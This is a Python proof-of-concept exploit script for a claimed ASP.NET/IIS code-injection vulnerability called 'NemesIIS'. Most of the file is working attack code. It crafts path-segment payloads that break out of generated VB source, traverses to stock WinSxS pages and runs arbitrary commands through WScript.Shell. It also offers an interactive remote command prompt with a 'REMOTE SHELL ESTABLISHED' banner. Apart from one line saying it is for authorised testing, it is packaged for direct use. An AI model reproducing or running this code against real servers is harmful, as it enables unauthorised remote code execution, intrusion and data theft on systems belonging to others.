#!/usr/bin/env python3
"""CVE-2026-142748 ("NemesIIS"): ASP.NET runtime-compilation code injection, proof of concept.

For systems you are authorised to test.

    python3 universal_poc.py https://iis.example.com/              interactive command prompt
    python3 universal_poc.py https://iis.example.com/ -c whoami    one command
    python3 universal_poc.py https://iis.example.com/ --check      code-execution check, starts no process
    python3 universal_poc.py https://iis.example.com/app/ -t "C:\\inetpub\\app\\page.aspx"   chosen target file

How it works (details in analysis.md):

  * The first path segment (the "alias") ends the #ExternalSource("...") directive that ASP.NET writes
    into generated VB and continues with source text. It leaves __BuildControlTree and adds a field
    initializer, so the code runs when the handler factory creates the page.
  * A cookieless session token followed by "/.." right before "?" makes IIS take part of the query
    string as path. ASP.NET validates Request.Path (reduced to /zz) and compiles Request.FilePath.
  * "..." segments walk from the application directory to the drive root (legacy path handling), so the
    compiled file can be any file on the application's volume that compiles as VB. On Windows Server
    the stock targets are compressed component-store copies of framework pages under WinSxS.

The command travels in a request header and its output comes back as the response body. Every command
is one GET; the page is compiled on the first one and reused afterwards. At the interactive prompt,
.help lists the controls that are handled locally.

Limits: the target file's first pragma site must be inside a Sub (true for the stock targets and for
pages without server controls or script blocks); the application must use legacy path handling (no
httpRuntime targetFramework >= 4.6.2); the target must be on the application's volume; commands must be
ASCII and non-interactive; the application directory plus the target path must fit the 32-segment URL
limit of IIS (stock WinSxS targets: application directory at most 8 levels below the drive root).
"""
from __future__ import annotations

import argparse
import dataclasses
import datetime
import http.client
import json
import logging
import os
import secrets
import shutil
import ssl
import sys
import time
import urllib.parse
from typing import Dict, Iterable, List, Optional, Sequence, TextIO, Tuple

try:
    import readline  # noqa: F401  (line editing and history for the interactive prompt, where available)
except ImportError:
    pass

LOG = logging.getLogger("nemesiis")

# U+201C / U+201D are string delimiters to vbc and U+2028 is a line terminator; ASCII '"' cannot be part
# of a path. Written with chr() so that this file stays ASCII.
QUOTE_OPEN, QUOTE_CLOSE, LINE_SEP = chr(0x201C), chr(0x201D), chr(0x2028)

SENTINEL = "@NEM@"            # starts every response produced by the injected code
COMMAND_HEADER = "X-C"        # request header the injected code reads the command line from
CHECK_OPERANDS = (104729, 7919)  # the check prints the first Mod the second ('*' and '+' cannot be in a path)
ALIAS_MAX_CHARS = 255         # one path segment
QUERY_PAD_CHARS = 400         # the query must outlast the stale path length or the worker process faults
MAX_URL_SEGMENTS = 32         # IIS serverRuntime/maxUrlSegments default; more gives 404.20
MAX_UP_LEVELS = 12            # "..." segments used when the segment budget allows; extra ones are harmless
DEFAULT_TIMEOUT = 90.0
DEFAULT_USER_AGENT = "Mozilla/5.0 (compatible; nemesiis-poc)"

EXIT_OK, EXIT_FAILED, EXIT_ERROR = 0, 1, 2


@dataclasses.dataclass(frozen=True)
class StockTarget:
    """A file shipped with Windows that ASP.NET compiles as a dependency-free VB page."""

    path: str     # relative to the drive root, forward slashes
    seen_on: str  # where it was lab-confirmed


# Component-store directory names are derived from the component identity, so they are the same on every
# host at that component version. Other builds need their own entries: tools/find_vb_targets.ps1 lists
# candidates on a host (rows with Stored=compressed, Runnable=True); pass them with --target or keep them
# in a --targets-file.
STOCK_TARGETS: Tuple[StockTarget, ...] = (
    StockTarget(
        "Windows/WinSxS/amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f/error.aspx",
        "Windows Server 2022 (build 20348), .NET Framework 4.8 in-box component",
    ),
    StockTarget(
        "Windows/WinSxS/amd64_tsportalwebpart_31bf3856ad364e35_10.0.20348.1_none_be04efa9b8a1c1d2/Default.aspx",
        "Windows Server 2022 (build 20348), RD Web Access component, role not installed",
    ),
)


class PocError(Exception):
    """Anything that stops the run and should be reported to the operator."""


class TransportError(PocError):
    """The HTTP exchange itself failed."""


# --------------------------------------------------------------------------------------------------
# Request construction
# --------------------------------------------------------------------------------------------------

def build_alias(statement: str) -> str:
    """Return the alias segment: directive breakout plus one statement run at page construction."""
    lines = [
        "a:" + QUOTE_CLOSE + ",1)",       # "a:" marks the mapped path "too long" for the gate; the rest ends the directive
        "#If N=0", "#Const N=1",          # the alias is replayed at every pragma site: only the first one counts
        "End Sub",                        # leave __BuildControlTree
        "Dim z=G",                        # field initializer: runs in the page constructor
        "Function G",
        "Dim c=HttpContext.Current",
        statement,
        "c.Response.End",                 # outside a cancellable period: flush and complete the request
        "End Function",
        "Sub F(__ctrl As Page)",          # takes over the remainder of the original method body
        "#End If",
        "'",                              # comments out the rest of the original directive line
    ]
    alias = LINE_SEP.join(lines)
    if len(alias) > ALIAS_MAX_CHARS:
        raise PocError(f"alias segment is {len(alias)} chars, limit is {ALIAS_MAX_CHARS}")
    if any(ch in alias for ch in '/\\"<>|*?'):
        raise PocError("alias contains a character that cannot be in a path segment")
    return alias


def exec_alias() -> str:
    sentinel = QUOTE_OPEN + SENTINEL + QUOTE_CLOSE
    shell = "CreateObject(" + QUOTE_OPEN + "WScript.Shell" + QUOTE_CLOSE + ")"
    header = "c.Request.Headers(" + QUOTE_OPEN + COMMAND_HEADER + QUOTE_CLOSE + ")"
    return build_alias(f"c.Response.Write({sentinel} & {shell}.Exec({header}).StdOut.ReadAll)")


def check_alias() -> str:
    sentinel = QUOTE_OPEN + SENTINEL + QUOTE_CLOSE
    return build_alias(f"c.Response.Write({sentinel} & {CHECK_OPERANDS[0]} Mod {CHECK_OPERANDS[1]})")


def encode_alias(alias: str) -> str:
    """Percent-encode everything outside the character set the lab runs used unencoded."""
    keep = set("ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789._:,()=-")
    return "".join(chr(b) if chr(b) in keep else f"%{b:02X}" for b in alias.encode("utf-8"))


def normalize_target(raw: str) -> str:
    """Accept C:\\dir\\file.aspx, \\dir\\file.aspx or dir/file.aspx; return dir/file.aspx."""
    path = raw.strip().replace("\\", "/")
    if len(path) >= 2 and path[1] == ":":
        path = path[2:]
    path = path.strip("/")
    if not path or any(seg in ("", ".", "..") for seg in path.split("/")):
        raise PocError(f"not a usable target path: {raw!r}")
    return path


def load_targets_file(path: str) -> List[str]:
    try:
        with open(path, "r", encoding="utf-8-sig") as handle:
            lines = [line.split("#", 1)[0].strip() for line in handle]
    except OSError as exc:
        raise PocError(f"cannot read targets file: {exc}") from exc
    return [normalize_target(line) for line in lines if line]


def build_request_target(base_path: str, alias: str, target: str, up_levels: Optional[int]) -> str:
    """Build the request target (path and query) for one alias and one target file.

    <base>/<alias>/...(/...)/<target>/<s x n>/(S(x))/..?x/../(..)/zz&pad=PPP

    IIS counts the segments of the path it ends up with: the application path, the S segments built
    here, "?x", S+1 times "..", and "zz". That has to stay within MAX_URL_SEGMENTS.
    """
    target_segments = [urllib.parse.quote(seg, safe="") for seg in target.split("/")]
    base_count = len([seg for seg in base_path.split("/") if seg])
    budget = (MAX_URL_SEGMENTS - 3 - base_count) // 2 - 1 - len(target_segments)   # "..." segments that still fit
    if up_levels is None:
        up_levels = min(MAX_UP_LEVELS, budget)
    if up_levels < 1 or up_levels > budget:
        raise PocError(f"{target!r} needs more URL segments than IIS accepts ({MAX_URL_SEGMENTS}): "
                       f"room for {max(budget, 0)} '...' segments, asked for {max(up_levels, 1)}")
    segments = [encode_alias(alias)] + ["..."] * up_levels + target_segments
    # Pop every segment after the application root plus the "?x" one: Request.Path becomes <base>zz.
    tail = "x" + "/.." * (len(segments) + 1) + "/zz"
    query = tail + "&pad=" + "P" * QUERY_PAD_CHARS
    return f"{base_path}{'/'.join(segments)}/{'s' * len(tail)}/(S(x))/..?{query}"


# --------------------------------------------------------------------------------------------------
# HTTP
# --------------------------------------------------------------------------------------------------

@dataclasses.dataclass(frozen=True)
class Endpoint:
    scheme: str
    host: str
    port: int
    base_path: str  # application path, starts and ends with "/"

    @classmethod
    def parse(cls, url: str) -> "Endpoint":
        parts = urllib.parse.urlsplit(url if "://" in url else "http://" + url)
        if parts.scheme not in ("http", "https") or not parts.hostname:
            raise PocError(f"not an http(s) URL: {url!r}")
        if parts.query or parts.fragment:
            raise PocError("give the application URL without query or fragment")
        try:
            port = parts.port or (443 if parts.scheme == "https" else 80)
        except ValueError as exc:
            raise PocError(f"bad port in {url!r}") from exc
        base = parts.path or "/"
        if not base.endswith("/"):
            base += "/"
        return cls(parts.scheme, parts.hostname, port, base)

    @property
    def authority(self) -> str:
        host = f"[{self.host}]" if ":" in self.host else self.host
        default = 443 if self.scheme == "https" else 80
        return host if self.port == default else f"{host}:{self.port}"

    @property
    def origin(self) -> str:
        return f"{self.scheme}://{self.authority}"


@dataclasses.dataclass(frozen=True)
class HttpResult:
    status: int
    body: bytes
    seconds: float

    @property
    def text(self) -> str:
        return self.body.decode("utf-8", errors="replace")


class Transport:
    """Sends the request target byte for byte; http.client does not normalise dot segments."""

    def __init__(self, endpoint: Endpoint, timeout: float, verify_tls: bool,
                 proxy: Optional[str], user_agent: str) -> None:
        self._endpoint = endpoint
        self._timeout = timeout
        self._user_agent = user_agent
        self._proxy: Optional[Tuple[str, int]] = None
        if proxy:
            parts = urllib.parse.urlsplit(proxy if "://" in proxy else "http://" + proxy)
            if parts.scheme != "http" or not parts.hostname:
                raise PocError(f"only http:// proxies are supported: {proxy!r}")
            self._proxy = (parts.hostname, parts.port or 8080)
        self._tls: Optional[ssl.SSLContext] = None
        if endpoint.scheme == "https":
            self._tls = ssl.create_default_context()
            if not verify_tls:
                self._tls.check_hostname = False
                self._tls.verify_mode = ssl.CERT_NONE

    def _connect(self) -> Tuple[http.client.HTTPConnection, bool]:
        """Return (connection, use_absolute_target)."""
        ep = self._endpoint
        if ep.scheme == "https":
            if self._proxy:
                conn: http.client.HTTPConnection = http.client.HTTPSConnection(
                    self._proxy[0], self._proxy[1], timeout=self._timeout, context=self._tls)
                conn.set_tunnel(ep.host, ep.port)
            else:
                conn = http.client.HTTPSConnection(ep.host, ep.port, timeout=self._timeout, context=self._tls)
            return conn, False
        if self._proxy:
            return http.client.HTTPConnection(self._proxy[0], self._proxy[1], timeout=self._timeout), True
        return http.client.HTTPConnection(ep.host, ep.port, timeout=self._timeout), False

    def get(self, request_target: str, headers: Optional[Dict[str, str]] = None) -> HttpResult:
        started = time.monotonic()
        try:
            conn, absolute = self._connect()
        except (OSError, http.client.HTTPException) as exc:
            raise TransportError(f"cannot set up connection: {exc}") from exc
        try:
            wire_target = self._endpoint.origin + request_target if absolute else request_target
            conn.putrequest("GET", wire_target, skip_host=True, skip_accept_encoding=True)
            conn.putheader("Host", self._endpoint.authority)
            conn.putheader("User-Agent", self._user_agent)
            conn.putheader("Accept", "*/*")
            conn.putheader("Connection", "close")
            for name, value in (headers or {}).items():
                conn.putheader(name, value)
            conn.endheaders()
            response = conn.getresponse()
            try:
                body = response.read()
            except http.client.IncompleteRead as exc:
                body = exc.partial
            return HttpResult(response.status, body, time.monotonic() - started)
        except (OSError, http.client.HTTPException) as exc:
            raise TransportError(f"{type(exc).__name__}: {exc}") from exc
        finally:
            conn.close()


# --------------------------------------------------------------------------------------------------
# Exploit logic
# --------------------------------------------------------------------------------------------------

STATUS_HINTS = {
    400: "request rejected before compilation (cookieless stage not effective here, or a front end blocked it)",
    401: "the application path requires authentication",
    403: "the application path refused the request",
    404: "target file not on this host, ASP.NET not enabled, application targets 4.6.2 or later, or host patched",
    500: "target reached but the injected page did not compile or run (file not usable as a VB page with this "
         "alias, or WScript.Shell unavailable)",
}


class Session:
    """One application URL plus the target file that worked."""

    def __init__(self, transport: Transport, endpoint: Endpoint, up_levels: Optional[int]) -> None:
        self._transport = transport
        self._endpoint = endpoint
        self._up_levels = up_levels
        self._last_failure = "no request sent"
        self.target: Optional[str] = None

    def _send(self, alias: str, target: str, headers: Optional[Dict[str, str]], action: str) -> Optional[str]:
        """Send one request. Return the text after the sentinel, or None when the code did not run."""
        request_target = build_request_target(self._endpoint.base_path, alias, target, self._up_levels)
        result = self._transport.get(request_target, headers)
        text = result.text
        ran = result.status == 200 and text.startswith(SENTINEL)
        LOG.debug("%s %s -> HTTP %d, %d bytes, %.1fs", action, target, result.status, len(result.body), result.seconds,
                  extra={"fields": {"action": action, "target": target, "status": result.status,
                                    "bytes": len(result.body), "seconds": round(result.seconds, 2), "ran": ran,
                                    "request_chars": len(request_target)}})
        if ran:
            return text[len(SENTINEL):]
        hint = STATUS_HINTS.get(result.status, "unexpected response (proxy, WAF or custom error page?)")
        LOG.debug("not executed: %s", hint)
        self._last_failure = f"HTTP {result.status}: {hint}"
        return None

    @property
    def last_failure(self) -> str:
        return self._last_failure

    def check(self, target: str) -> bool:
        """Compile and run code that prints a computed number. Starts no process on the target."""
        answer = self._send(check_alias(), target, None, "check")
        return answer is not None and answer.strip() == str(CHECK_OPERANDS[0] % CHECK_OPERANDS[1])

    def execute(self, command_line: str, target: Optional[str] = None) -> Optional[str]:
        """Run a command line in the worker process identity and return its standard output."""
        if not command_line.isascii() or not command_line.isprintable():
            raise PocError("command must be printable ASCII (it travels in a request header)")
        return self._send(exec_alias(), target or self._require_target(), {COMMAND_HEADER: command_line}, "exec")

    def _require_target(self) -> str:
        if self.target is None:
            raise PocError("no working target selected")
        return self.target

    def select_target(self, candidates: Sequence[str], probe_command: Optional[str]) -> Optional[str]:
        """Try candidates in order; return the output of the first that works (check output is '')."""
        for candidate in candidates:
            if probe_command is None:
                output: Optional[str] = "" if self.check(candidate) else None
            else:
                output = self.execute(probe_command, candidate)
            if output is not None:
                self.target = candidate
                return output
        return None


def cmd_wrap(command: str) -> str:
    """Run through cmd.exe so that built-ins work, with stderr folded into stdout."""
    return f'cmd.exe /s /c "( {command} ) 2>&1"'


def interactive_shell(session: Session, candidates: Sequence[str], ui: PromptUi, splash: bool) -> int:
    """Command prompt: one request per command, working directory tracked on the client."""
    LOG.info("Obtaining remote shell...")
    first = session.select_target(candidates, cmd_wrap("whoami & cd"))
    if first is None:
        LOG.error("No shell: %s", session.last_failure)
        return EXIT_FAILED
    lines = [ln.strip() for ln in first.splitlines() if ln.strip()]
    identity, cwd = (lines[0], lines[-1]) if len(lines) >= 2 else ("?", "C:\\")
    LOG.debug("identity %s, target file %s", identity, session.target)
    if splash:
        ui.show_splash()
    # input() writes the prompt to stdout, and uses readline only when stdin and stdout are terminals.
    stdout_tty = sys.stdout.isatty()
    prompt = ui.prompt(plain=not stdout_tty, guard=stdout_tty and sys.stdin.isatty() and "readline" in sys.modules)
    marker = "__NEM_" + secrets.token_hex(4) + "__"
    while True:
        try:
            command = input(prompt).strip()
        except EOFError:
            sys.stdout.write("\n")
            break
        if not command:
            continue
        control = command.lower()
        if control in (".exit", ".quit", "exit", "quit"):
            break
        if control == ".help":
            ui.show_notes(f"{name:<7}{text}" for name, text in LOCAL_CONTROLS)
            continue
        if control == ".info":
            ui.show_notes((f"identity           {identity}", f"working directory  {cwd}",
                           f"target file        {session.target}"))
            continue
        try:
            output = session.execute(f'cmd.exe /s /c "cd /d "{cwd}" && ( {command} ) 2>&1 & echo {marker} & cd"')
        except PocError as exc:
            LOG.error("%s", exc)
            continue
        if output is None:
            LOG.error("Command not executed: %s", session.last_failure)
            continue
        body, found, after = output.rpartition(marker)
        if found:
            new_cwd = [ln.strip() for ln in after.splitlines() if ln.strip()]
            cwd = new_cwd[-1] if new_cwd else cwd
        else:
            body = output
        if body.strip():
            sys.stdout.write(body.rstrip() + "\n")
        sys.stdout.flush()
    return EXIT_OK


# --------------------------------------------------------------------------------------------------
# CLI
# --------------------------------------------------------------------------------------------------

Rgb = Tuple[int, int, int]

# Look of the interactive mode, modelled on the public demo. Colours are sampled from its screenshot.
ART = (                                                 # FIGlet "standard" letters, 46 columns
    r" _   _ _____ __  __ _____ ____  ___ ___ ____  ",
    r"| \ | | ____|  \/  | ____/ ___||_ _|_ _/ ___| ",
    r"|  \| |  _| | |\/| |  _| \___ \ | | | |\___ \ ",
    r"| |\  | |___| |  | | |___ ___) || | | | ___) |",
    r"|_| \_|_____|_|  |_|_____|____/|___|___|____/ ",
)
ART_EDGE: Rgb = (96, 36, 176)                           # the letters shade from edge to middle and back
ART_MIDDLE: Rgb = (200, 76, 204)
BOX_INNER = 49
BOX_BORDER: Rgb = (219, 229, 80)
NOTICE = "!!!  REMOTE SHELL ESTABLISHED  !!!"
NOTICE_COLOR: Rgb = (104, 228, 30)
HELP_HINT = "Type .help for local console controls."
HINT_COLOR: Rgb = (128, 128, 128)
PROMPT_NAME: Rgb = (201, 38, 206)
PROMPT_IIS: Rgb = (28, 223, 212)
PROMPT_HOST: Rgb = (118, 210, 72)
PROMPT_MARK: Rgb = (244, 248, 124)
LOCAL_CONTROLS = (                                      # handled by the prompt, never sent to the target
    (".help", "show this list"),
    (".info", "identity, working directory and target file of this session"),
    (".exit", "leave the prompt (also .quit, exit, quit)"),
)


class PromptUi:
    """Splash, prompt and local notes of the interactive mode. Plain text when colour is off."""

    def __init__(self, stream: TextIO, color: bool, truecolor: bool) -> None:
        self._stream = stream
        self._color = color
        self._truecolor = truecolor

    def _foreground(self, rgb: Rgb) -> str:
        if self._truecolor:
            return "38;2;%d;%d;%d" % rgb
        red, green, blue = (round(value / 255 * 5) for value in rgb)    # 6x6x6 cube of the 256-colour palette
        return "38;5;%d" % (16 + 36 * red + 6 * green + blue)

    def _paint(self, text: str, rgb: Rgb, bold: bool = False, guard: bool = False) -> str:
        if not self._color:
            return text
        start, end = f"\x1b[{'1;' if bold else ''}{self._foreground(rgb)}m", "\x1b[0m"
        if guard:                # readline counts every prompt character unless escapes are marked non-printing
            start, end = f"\x01{start}\x02", f"\x01{end}\x02"
        return f"{start}{text}{end}"

    def _art_row(self, row: str) -> str:
        if not self._color:
            return row.rstrip()
        last = len(row) - 1
        cells = []
        for column, char in enumerate(row):
            weight = 1 - abs(2 * column / last - 1)                     # 0 at both edges, 1 in the middle
            shade = tuple(round(a + (b - a) * weight) for a, b in zip(ART_EDGE, ART_MIDDLE))
            cells.append(char if char == " " else f"\x1b[{self._foreground(shade)}m{char}")
        return "".join(cells).rstrip() + "\x1b[0m"

    def show_splash(self) -> None:
        """Letters, notice box and hint, every line centred on the terminal."""
        width = terminal_width(self._stream)
        border = "+" + "-" * BOX_INNER + "+"
        notice = "|" + NOTICE.center(BOX_INNER - 1) + "|"               # one column short of the border, as in the demo

        def centred(columns: int, text: str) -> str:
            return " " * max(0, (width - columns) // 2) + text

        lines = [centred(len(ART[0]), self._art_row(row)) for row in ART]
        lines.append(centred(len(border), self._paint(border, BOX_BORDER)))
        lines.append(centred(len(notice), self._paint(notice, NOTICE_COLOR, bold=True)))
        lines.append(centred(len(border), self._paint(border, BOX_BORDER)))
        lines.append(centred(len(HELP_HINT), self._paint(HELP_HINT, HINT_COLOR)))
        self._stream.write("\n" + "\n".join(lines) + "\n\n")
        self._stream.flush()

    def show_notes(self, notes: Iterable[str]) -> None:
        for note in notes:
            self._stream.write(self._paint("  " + note, HINT_COLOR) + "\n")
        self._stream.flush()

    def prompt(self, plain: bool, guard: bool) -> str:
        """Prompt text for input(). guard marks the escape sequences as non-printing for readline."""
        if plain or not self._color:
            return "nemesIIS@remote > "
        return (self._paint("nemes", PROMPT_NAME, True, guard) + self._paint("IIS", PROMPT_IIS, True, guard)
                + self._paint("@remote", PROMPT_HOST, False, guard) + " " + self._paint(">", PROMPT_MARK, True, guard)
                + " ")


def terminal_width(stream: TextIO) -> int:
    try:
        return os.get_terminal_size(stream.fileno()).columns
    except (AttributeError, ValueError, OSError):
        return shutil.get_terminal_size().columns


def truecolor_supported() -> bool:
    """24-bit colour: Windows consoles in VT mode, and terminals that announce it."""
    return os.name == "nt" or os.environ.get("COLORTERM", "").lower() in ("truecolor", "24bit")


def ansi_supported(stream: object) -> bool:
    """True when escape sequences will be interpreted on this stream (enables VT mode on Windows consoles)."""
    if "NO_COLOR" in os.environ or not getattr(stream, "isatty", lambda: False)():
        return False
    if os.name != "nt":
        return True
    try:
        import ctypes
        kernel32 = ctypes.windll.kernel32  # type: ignore[attr-defined]
        handle = kernel32.GetStdHandle(-12)            # STD_ERROR_HANDLE
        mode = ctypes.c_uint32()
        if not kernel32.GetConsoleMode(handle, ctypes.byref(mode)):
            return False
        vt_processing = 0x0004                         # ENABLE_VIRTUAL_TERMINAL_PROCESSING
        return bool(mode.value & vt_processing) or bool(kernel32.SetConsoleMode(handle, mode.value | vt_processing))
    except (AttributeError, OSError):
        return False


class ConsoleFormatter(logging.Formatter):
    """Status lines in the style of the public demo: a dim, bulleted line per step."""

    def __init__(self, color: bool, bullet: str) -> None:
        super().__init__()
        self._color = color
        self._bullet = bullet

    def format(self, record: logging.LogRecord) -> str:
        message = record.getMessage()
        if record.levelno >= logging.WARNING:
            line = f"  ! {message}"
            return f"\x1b[31m{line}\x1b[0m" if self._color else line
        line = f"  {self._bullet} {message}" if record.levelno == logging.INFO else f"    {message}"
        return f"\x1b[2m{line}\x1b[0m" if self._color else line


class JsonLinesFormatter(logging.Formatter):
    def format(self, record: logging.LogRecord) -> str:
        entry = {
            "ts": datetime.datetime.fromtimestamp(record.created, datetime.timezone.utc).isoformat(timespec="milliseconds"),
            "level": record.levelname,
            "message": record.getMessage(),
        }
        entry.update(getattr(record, "fields", {}))
        return json.dumps(entry, ensure_ascii=True)


def configure_logging(verbose: bool, color: bool, log_file: Optional[str]) -> None:
    LOG.setLevel(logging.DEBUG)
    encoding = (getattr(sys.stderr, "encoding", None) or "ascii")
    try:
        chr(0x2022).encode(encoding)
        bullet = chr(0x2022)
    except (UnicodeEncodeError, LookupError):
        bullet = "*"
    console = logging.StreamHandler(sys.stderr)
    console.setLevel(logging.DEBUG if verbose else logging.INFO)
    console.setFormatter(ConsoleFormatter(color, bullet))
    LOG.addHandler(console)
    if log_file:
        try:
            handler = logging.FileHandler(log_file, encoding="utf-8")
        except OSError as exc:
            raise PocError(f"cannot open log file: {exc}") from exc
        handler.setLevel(logging.DEBUG)
        handler.setFormatter(JsonLinesFormatter())
        LOG.addHandler(handler)


def parse_args(argv: Optional[Sequence[str]]) -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        prog="universal_poc.py",
        description="CVE-2026-142748 (NemesIIS) proof of concept. For systems you are authorised to test.",
        epilog="Without -c or --check an interactive prompt is started. Each command is one GET request.",
    )
    parser.add_argument("url", nargs="?", help="application URL, e.g. https://iis.example.com/ or https://iis.example.com/app/")
    mode = parser.add_mutually_exclusive_group()
    mode.add_argument("-c", "--command", metavar="CMD", help="run one command through cmd.exe, print its output, exit")
    mode.add_argument("--check", action="store_true",
                      help="only prove code execution: the injected code prints a computed number, no process is started")
    mode.add_argument("--list-targets", action="store_true", help="print the built-in stock targets and exit")
    parser.add_argument("-t", "--target", action="append", metavar="PATH",
                        help="file on the application's volume that compiles as VB (C:\\dir\\page.aspx or dir/page.aspx); "
                             "repeatable, tried in order; default: built-in stock targets")
    parser.add_argument("--targets-file", metavar="FILE",
                        help="text file with one target path per line ('#' starts a comment); tried after any --target")
    parser.add_argument("--up", type=int, default=None, metavar="N",
                        help="number of '...' segments: at least the depth of the application directory plus one, "
                             f"more is harmless (default: as many as the {MAX_URL_SEGMENTS}-segment URL limit of IIS "
                             f"allows, at most {MAX_UP_LEVELS})")
    parser.add_argument("--timeout", type=float, default=DEFAULT_TIMEOUT, metavar="SEC",
                        help=f"per-request timeout; the first request compiles (default {DEFAULT_TIMEOUT:.0f})")
    parser.add_argument("-k", "--insecure", action="store_true", help="do not verify the TLS certificate")
    parser.add_argument("--proxy", metavar="URL", help="HTTP proxy, e.g. http://127.0.0.1:8080")
    parser.add_argument("--user-agent", default=DEFAULT_USER_AGENT, metavar="UA")
    parser.add_argument("--log-file", metavar="PATH", help="append one JSON line per request to this file")
    parser.add_argument("-v", "--verbose", action="store_true", help="show per-request status lines")
    parser.add_argument("--no-color", action="store_true", help="plain output (also honoured: NO_COLOR)")
    parser.add_argument("--no-banner", action="store_true", help="do not print the splash in interactive mode")
    args = parser.parse_args(argv)
    if not args.list_targets and not args.url:
        parser.error("url is required")
    if args.up is not None and args.up < 1:
        parser.error("--up must be at least 1")
    if args.timeout <= 0:
        parser.error("--timeout must be positive")
    return args


def run(args: argparse.Namespace, color: bool) -> int:
    if args.list_targets:
        for stock in STOCK_TARGETS:
            sys.stdout.write(f"{stock.path}\n    {stock.seen_on}\n")
        return EXIT_OK
    endpoint = Endpoint.parse(args.url)
    transport = Transport(endpoint, args.timeout, not args.insecure, args.proxy, args.user_agent)
    session = Session(transport, endpoint, args.up)
    candidates: List[str] = [normalize_target(t) for t in (args.target or [])]
    if args.targets_file:
        candidates += load_targets_file(args.targets_file)
    if not candidates:
        candidates = [stock.path for stock in STOCK_TARGETS]

    if args.check:
        LOG.info("Checking %s ...", endpoint.origin + endpoint.base_path)
        if session.select_target(candidates, None) is None:
            LOG.error("Not confirmed: %s", session.last_failure)
            return EXIT_FAILED
        LOG.info("Vulnerable: injected code ran (target %s)", session.target)
        return EXIT_OK

    if args.command is not None:
        output = session.select_target(candidates, cmd_wrap(args.command))
        if output is None:
            LOG.error("Command not executed: %s", session.last_failure)
            return EXIT_FAILED
        sys.stdout.write(output if output.endswith("\n") or not output else output + "\n")
        return EXIT_OK

    ui = PromptUi(sys.stderr, color, truecolor_supported())
    return interactive_shell(session, candidates, ui, splash=not args.no_banner)


def main(argv: Optional[Sequence[str]] = None) -> int:
    args = parse_args(argv)
    for stream in (sys.stdout, sys.stderr):
        if hasattr(stream, "reconfigure"):
            stream.reconfigure(errors="replace")
    try:
        color = not args.no_color and ansi_supported(sys.stderr)
        configure_logging(args.verbose, color, args.log_file)
        return run(args, color)
    except TransportError as exc:
        LOG.error("Connection problem: %s", exc)
        return EXIT_ERROR
    except PocError as exc:
        LOG.error("%s", exc)
        return EXIT_ERROR
    except KeyboardInterrupt:
        sys.stderr.write("\n")
        return 130


if __name__ == "__main__":
    sys.exit(main())
